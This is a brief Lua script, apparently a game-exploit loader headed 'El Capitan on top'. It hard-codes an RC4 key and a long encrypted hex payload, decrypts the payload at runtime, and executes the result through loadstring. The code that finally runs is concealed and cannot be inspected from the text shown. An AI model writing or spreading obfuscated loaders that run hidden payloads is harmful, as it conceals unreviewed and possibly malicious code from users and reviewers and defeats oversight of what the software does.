--[[ ⚓ El Capitan on top ]]
local k="ec1c835376b4c8679a8580770c27434b542e57725e76a4a286514be01fb1eb25"
local d="56ebcb36c9b57602d0457d944ed63dd97d4b75167dc3ce556155e2e6ddd7c52e773c71a1ca6614f6ea65018e05049ef5a603a802c47e94fe24ddbc8df880e75650271d773eedb384f8acc19a0f328fdabd4e2cdd60088211689b05cea802459ad680fab986494df8e4e4e172e1cd88178653e2668d9ad847b15c3647f89918b08f96b9a1dfa72b8a5ecfff501190997510fba321ad778db6553b717f32563987b4628906f822d0eac3a8f62c1d6160339315bfa04bba9374cf05d003ad247fcbc5572d34894721b261803b4155fe7d6782b920b1f5adab3f05c80f860ea3e47a46edd7457c8738d9af27dc9b5d220fad747cb05458c8101bd8ebe2fa9851ed23e577870732421cbf41bb88a51cf00911f3a5f4f0ab9083566d1521a60e92139c317ea3e1a05ee580feaf2d80294047aba4cc6bf5016d7f687887ecfd1e53ddff19bf8f5052c9c3842840336626b6ec0e89e44af1602c15cd659af5703824b0fc"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
